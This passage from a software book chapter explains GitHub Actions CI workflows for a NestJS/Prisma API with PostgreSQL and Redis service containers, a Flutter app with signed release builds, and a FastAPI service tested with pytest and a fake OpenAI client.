| `ports` | Publishes the container port on the runner, so your steps reach it at `localhost:5433` |
| `options` | Extra `docker run` flags. The `--health-*` flags make GitHub **wait until PostgreSQL is ready** before your first step runs |

> **Note:** Service containers need a **Linux** runner. When the job itself runs directly on the runner (the normal case), you reach services through `localhost` and the published port. When the job runs inside a container (`container:` key), you reach them by the service name instead (`postgres:5432`), as in Docker Compose (Chapter 33).

The ports match `.env.test` from Chapter 24 (`localhost:5433` for PostgreSQL, `localhost:6380` for Redis), so the same `npm run test:e2e` works on your laptop and in CI.

### The workflow

```yaml
# .github/workflows/api.yml
name: API CI

on:
  pull_request:
    paths: ['apps/api/**', '.github/workflows/api.yml']
  push:
    branches: [main]
    paths: ['apps/api/**', '.github/workflows/api.yml']

permissions:
  contents: read

concurrency:
  group: api-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

defaults:
  run:
    shell: bash
    working-directory: apps/api

jobs:
  test:
    name: Lint, unit, migrations, e2e
    runs-on: ubuntu-latest
    timeout-minutes: 20

    services:
      postgres:
        image: postgres:17
        env:
          POSTGRES_USER: test
          POSTGRES_PASSWORD: test
          POSTGRES_DB: bloodbridge_test
        ports: ['5433:5432']
        options: >-
          --health-cmd "pg_isready -U test -d bloodbridge_test"
          --health-interval 5s --health-timeout 5s --health-retries 10
      redis:
        image: redis:7-alpine
        ports: ['6380:6379']
        options: >-
          --health-cmd "redis-cli ping"
          --health-interval 5s --health-timeout 3s --health-retries 10

    env:
      # Throwaway values for throwaway containers: not secrets.
      # Needed from the first step, because "npm ci" runs "prisma generate" (postinstall)
      # and prisma.config.ts reads DATABASE_URL with env().
      DATABASE_URL: postgresql://test:test@localhost:5433/bloodbridge_test
      REDIS_URL: redis://localhost:6380
      NODE_ENV: test

    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false

      - uses: actions/setup-node@v7
        with:
          node-version-file: apps/api/.nvmrc
          cache: npm
          cache-dependency-path: apps/api/package-lock.json

      - name: Install (also runs prisma generate)
        run: npm ci

      - name: Check the Prisma CLI is version 7
        run: npx prisma --version | grep -E '^prisma +: 7\.'

      - name: Validate and format-check the schema
        run: |
          npx prisma validate
          npx prisma format --check

      - run: npm run lint
      - name: Type-check (including test files)
        run: npx tsc --noEmit -p tsconfig.json
      - name: Unit tests with coverage
        run: npm run test:cov -- --ci

      - name: Apply all migrations to the empty database
        run: npx prisma migrate deploy

      - name: Fail if schema.prisma has changes without a migration
        run: |
          set +e
          npx prisma migrate diff \
            --from-config-datasource \
            --to-schema prisma/schema.prisma \
            --exit-code
          code=$?
          if [ "$code" -eq 2 ]; then
            echo "::error file=apps/api/prisma/schema.prisma::Schema changed without a migration." \
              "Run 'npx prisma migrate dev --name <change>' and commit the migration folder."
          fi
          exit "$code"

      - name: End-to-end tests (supertest against the real database)
        run: npm run test:e2e -- --ci

      - name: Build
        run: npm run build

      - name: Upload coverage
        if: ${{ !cancelled() }}
        uses: actions/upload-artifact@v7
        with:
          name: api-coverage
          path: apps/api/coverage/
          retention-days: 7
```

What each Prisma step protects you from:

| Step | Catches |
|---|---|
| `npm ci` → `postinstall: prisma generate` | A schema that does not generate; the generated client is never committed (Chapter 31), so CI always builds it fresh |
| `prisma --version` check | Someone installed `prisma@latest`, which is now Prisma 8 and does not understand a Prisma 7 project (Chapter 31) |
| `prisma validate` / `format --check` | Schema syntax errors and unformatted schemas |
| `migrate deploy` on an empty database | Migrations that do not apply cleanly in order: a missing migration, a hand-edited SQL typo, an extension that is not created |
| `migrate diff --exit-code` | A developer changed `schema.prisma` but forgot to run `migrate dev` and commit the migration. Exit code 2 means "different" |
| e2e tests | SQL that compiles but returns wrong data; constraints and cascades that behave differently from what the code expects |

Because `pretest:e2e` (Chapter 24) also runs `prisma migrate deploy`, the e2e step would apply migrations by itself. Running `migrate deploy` as its own step anyway makes a migration failure show up as a clearly named red step instead of a confusing test failure.

> **Difference:** **service containers vs Testcontainers vs a shared test database.** **Service containers** are declared in the workflow and start before the job: simple, fast, and the same for every test file. **Testcontainers** (a library for Node, Python, Java and others) starts containers from inside the test code, so each test suite can get its own fresh database, and the same code works locally without Compose. A **shared, long-lived test database** on a server is the worst option: runs interfere with each other and leftover data makes tests flaky.

> **Warning:** The CI database URL is safe to write in the YAML because the container exists only for this job and holds fake data. A **real** database URL (staging or production) must never appear in a workflow file or in a test job. The `resetDatabase()` helper from Chapter 31 truncates whatever `DATABASE_URL` points to; keep its "refuse unless the URL contains `_test`" guard.

> **Common mistake:** Waiting for PostgreSQL with `sleep 10`. Sometimes it is ready in 2 seconds and you waste 8; sometimes the runner is slow and 10 is not enough, and the first test fails with `ECONNREFUSED 127.0.0.1:5433`. Use `--health-cmd` in `options`, which makes GitHub wait for the container to report healthy.

> **Real-world example:** A BloodBridge contributor added a `lastDonatedAt` field to the `Donor` model for the 90-day cooldown, ran `npx prisma db push` locally because it was quicker, and opened a pull request. Every test passed on her laptop. In CI, the `migrate diff --exit-code` step failed with "schema.prisma differs from the migrations": there was no migration, so production would have started without the column and crashed on the first query. She ran `npx prisma migrate dev --name add_last_donated_at`, committed the folder, and the check turned green.

> **In one line:** For NestJS and Prisma 7, start PostgreSQL and Redis as health-checked service containers, install with `npm ci` (which generates the client), check the Prisma major version, apply migrations with `migrate deploy`, fail on schema changes without a migration, then run unit and e2e tests and build.

## 34.18 Workflow: Flutter

Chapter 21 showed a first Flutter pipeline. Here is the complete version for the BloodBridge app, with current action versions, a pull-request APK for testers, and a signed App Bundle on version tags.

Pin the Flutter version in `pubspec.yaml`, so the app, your laptop (via FVM, if you use it) and CI agree:

```yaml
# pubspec.yaml (excerpt)
version: 1.4.0+12
environment:
  sdk: ^3.9.0
  flutter: 3.47.9            # exact version: flutter-action reads it in CI
```

```yaml
# .github/workflows/mobile.yml
name: Mobile CI

on:
  pull_request:
    paths: ['apps/mobile/**', '.github/workflows/mobile.yml']
  push:
    branches: [main]
    paths: ['apps/mobile/**', '.github/workflows/mobile.yml']
    tags: ['mobile-v*']        # mobile-v1.4.0 builds a signed release

permissions:
  contents: read

concurrency:
  group: mobile-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

defaults:
  run:
    shell: bash
    working-directory: apps/mobile

jobs:
  analyze-test:
    name: Format, analyze, test
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: true                   # Flutter SDK
          pub-cache: true               # ~/.pub-cache
      - run: flutter pub get --enforce-lockfile
      - name: Code generation (freezed, json_serializable, riverpod)
        run: dart run build_runner build --delete-conflicting-outputs
      - run: dart format --output=none --set-exit-if-changed lib test
      - run: flutter analyze --fatal-infos
      - run: flutter test --coverage
      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: flutter-coverage
          path: apps/mobile/coverage/lcov.info

  apk-preview:
    name: Debug APK for testers
    if: github.event_name == 'pull_request'
    needs: analyze-test
    runs-on: ubuntu-latest
    timeout-minutes: 25
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '17'
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: true
      - run: flutter pub get --enforce-lockfile
      - run: dart run build_runner build --delete-conflicting-outputs
      - name: Build a staging APK
        run: >
          flutter build apk --debug --flavor staging
          --dart-define=API_URL=${{ vars.STAGING_API_URL }}
      - uses: actions/upload-artifact@v7
        with:
          # archive: false uploads the .apk itself, not a zip. The artifact is then
          # named after the file (app-staging-debug.apk) and "name" is ignored.
          path: apps/mobile/build/app/outputs/flutter-apk/app-staging-debug.apk
          archive: false
          retention-days: 7

  android-release:
    name: Signed App Bundle
    if: startsWith(github.ref, 'refs/tags/mobile-v')
    needs: analyze-test
    runs-on: ubuntu-latest
    timeout-minutes: 30
    environment: play-store            # protected: secrets only after approval
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false
      - uses: actions/setup-java@v6
        with:
          distribution: temurin
          java-version: '17'
      - uses: subosito/flutter-action@v2
        with:
          flutter-version-file: apps/mobile/pubspec.yaml
          cache: false                 # no shared cache in a job with signing keys
      - run: flutter pub get --enforce-lockfile
      - run: dart run build_runner build --delete-conflicting-outputs

      - name: Restore the upload keystore
        env:
          KEYSTORE_BASE64: ${{ secrets.ANDROID_KEYSTORE_BASE64 }}
          KEY_PROPERTIES: ${{ secrets.ANDROID_KEY_PROPERTIES }}
        run: |
          echo "$KEYSTORE_BASE64" | base64 --decode > android/app/upload.jks
          echo "$KEY_PROPERTIES" > android/key.properties

      - name: Build the AAB
        env:
          MAPS_API_KEY: ${{ secrets.MAPS_API_KEY }}
        run: >
          flutter build appbundle --release --flavor prod
          --build-number=${{ github.run_number }}
          --dart-define=API_URL=${{ vars.PROD_API_URL }}
          --obfuscate --split-debug-info=build/symbols

      - name: Remove the keystore from the runner
        if: always()
        run: rm -f android/app/upload.jks android/key.properties

      - uses: actions/upload-artifact@v7
        with:
          name: app-prod-release-aab
          path: apps/mobile/build/app/outputs/bundle/prodRelease/app-prod-release.aab
      - uses: actions/upload-artifact@v7
        with:
          name: debug-symbols
          path: apps/mobile/build/symbols/
```

Notes on the important lines:

- **`--enforce-lockfile`** makes `pub get` fail if `pubspec.lock` does not satisfy `pubspec.yaml`, the Flutter equivalent of `npm ci`. Commit `pubspec.lock` for apps.
- **`build_runner`** must run in CI if generated files (`*.g.dart`, `*.freezed.dart`) are not committed. Some teams commit them to save time; then CI should check they are up to date.
- **`--fatal-infos`** makes even "info" lints fail the build. Choose the level your team agrees on and keep `main` at zero warnings.
- **`--build-number=${{ github.run_number }}`** gives every build a higher version code automatically. Google Play rejects an upload whose version code is not higher than the last one.
- The release job uses an **environment** (`play-store`), so the keystore secrets are released only after your approval, and only for tags.

> **Difference:** **APK vs AAB in CI.** An **APK** is a ready-to-install Android package; a debug APK from a pull request can be downloaded from the run page and installed on a tester's phone. An **AAB** (Android App Bundle) is what Google Play requires for uploads; Play generates optimised APKs from it for each device. CI builds APKs for people and AABs for the store.

> **Note:** iOS builds need a `macos-latest` runner (Xcode exists only on macOS), plus the signing certificate and provisioning profile stored as secrets; **fastlane** `match` is the common tool to manage them. macOS minutes cost much more than Linux minutes on private repositories, so run iOS builds only on release tags, and run tests and analysis on Linux.

> **In one line:** For Flutter, read the exact SDK version from `pubspec.yaml`, run `pub get --enforce-lockfile`, code generation, format, analyze and test on Linux, upload debug APKs for pull requests, and build signed, numbered App Bundles only on tags in a protected environment.

## 34.19 Workflow: FastAPI with pytest

ScamShield AI's API is Python with **uv** (Chapter 26). The pipeline follows the same pattern: install exactly the lock file, run the static checks, run the tests.

```yaml
# .github/workflows/scamshield-api.yml
name: ScamShield API CI

on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

concurrency:
  group: scamshield-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    env:
      UV_FROZEN: '1'                       # every uv command uses uv.lock as-is
      OPENAI_API_KEY: sk-test-not-a-real-key   # tests mock OpenAI; never call it from CI
    steps:
      - uses: actions/checkout@v7
        with:
          persist-credentials: false

      - name: Install uv
        uses: astral-sh/setup-uv@v10.3.3   # full version: this action has no v10 tag
        with:
          enable-cache: true               # caches uv's download cache

      - name: Install Python and dependencies
        run: uv sync --all-groups          # reads .python-version; installs dev tools too

      - run: uv run ruff format --check .
      - run: uv run ruff check --output-format=github .   # annotations on the PR
      - run: uv run mypy app
      - name: Tests
        run: uv run pytest -q --junitxml=reports/junit.xml --cov=app --cov-report=xml

      - uses: actions/upload-artifact@v7
        if: ${{ !cancelled() }}
        with:
          name: pytest-reports
          path: |
            reports/
            coverage.xml
```

The tests use FastAPI's `TestClient` and replace the OpenAI client with a fake through dependency overrides (Chapter 26), so they are fast, free and deterministic:

```python
# tests/test_classify.py
from fastapi.testclient import TestClient

from app.main import app
from app.llm import get_classifier          # the dependency the route uses


class FakeClassifier:
    async def classify(self, text: str) -> dict:
        # Deterministic answer: no network, no cost, no API key needed
        is_scam = "prize" in text.lower() or "inaam" in text.lower()
        return {"verdict": "scam" if is_scam else "safe", "confidence": 0.99}


app.dependency_overrides[get_classifier] = lambda: FakeClassifier()
client = TestClient(app)


def test_detects_prize_scam_in_roman_urdu():
    res = client.post("/v1/classify", json={"text": "Mubarak! Aap ka inaam nikla hai"})
    assert res.status_code == 200
    assert res.json()["verdict"] == "scam"


def test_rejects_empty_text():
    res = client.post("/v1/classify", json={"text": ""})
    assert res.status_code == 422          # Pydantic validation error
```

If you prefer plain pip, replace the uv steps with `actions/setup-python@v7` (`python-version-file: .python-version`, `cache: pip`) and `pip install -r requirements.txt -r requirements-dev.txt`.

> **Common mistake:** Calling the real OpenAI API from CI tests "to make sure it works". Every pull request then costs money, tests fail when the API is slow or rate-limited, model answers change over time, and your API key has to be a secret available to the test job. Mock the model in unit tests. Check real model behaviour with a separate, scheduled **evaluation** workflow that has its own small budget (Chapter 43).

> **Real-world example:** ScamShield AI's prompt and Urdu/English examples live in the repository. A scheduled workflow runs every Monday: it sends 50 labelled messages from a fixed evaluation set to the real model, compares the verdicts with the labels, writes precision and recall to the step summary, and fails if recall drops below the agreed threshold. Normal pull request CI never touches the API.

> **In one line:** For FastAPI, install with `uv sync` from the frozen lock file, run ruff, mypy and pytest with reports, and replace the OpenAI client with a fake so CI is fast, free and deterministic.
